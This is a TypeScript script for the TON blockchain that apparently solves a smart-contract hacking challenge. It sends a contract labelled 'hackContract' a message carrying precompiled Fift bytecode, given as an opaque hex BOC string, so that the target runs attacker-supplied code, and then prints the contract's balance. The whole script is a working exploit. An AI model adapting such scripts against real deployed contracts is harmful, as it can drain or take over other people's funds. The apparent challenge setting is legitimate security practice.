import '@ton/test-utils';
import {
    Address,
    beginCell,
    Cell,
    Contract,
    ContractProvider,
    fromNano,
    SendMode,
    Slice,
    toNano,
    TupleBuilder,
} from '@ton/core';
import { NetworkProvider } from '@ton/blueprint';

export async function run(provider: NetworkProvider) {
    const sender = provider.sender();
    if (!sender.address) throw new Error('Sender address is required');

    const hackAddress = Address.parse('EQCgXeMTCgOWTO47VfjWlqQQKeAJk8uHQNXW0kZfy3kkuAg4');
    const hackContract = provider.open(HackContract.fromAddress(hackAddress));

    console.log("sender", sender.address.toRawString());
    // with fift code
    const bocBase64 = "B5EE9C7241010101004A00009082089896808D08600143B68D36C3A52F0BC107BA995967091404A32F8259147DA1CD6CF1668525F7BCC8CF8508CE01FA0270CF0B6AC98306FB00F80F8B1008ED1EED50820AA63821E81D527E";
    const code = Cell.fromBoc(Buffer.from(bocBase64, 'hex'))
    const body = beginCell().storeUint(0, 32).storeRef(code[0]).endCell();
    await sender.send({ value: toNano('0.05'), to: hackAddress, body: body });

    // with tolk via mischiefer contract
    // do not know how to that ((

    console.log('balance', fromNano(await hackContract.getBalance()));
}

export class HackContract implements Contract {
    static fromAddress(address: Address) {
        return new HackContract(address);
    }

    readonly address: Address;

    private constructor(address: Address) {
        this.address = address;
    }

    async getBalance(provider: ContractProvider) {
        let builder = new TupleBuilder();
        let source = (await provider.get('balance', builder.build())).stack;
        return source.readBigNumber();
    }
}
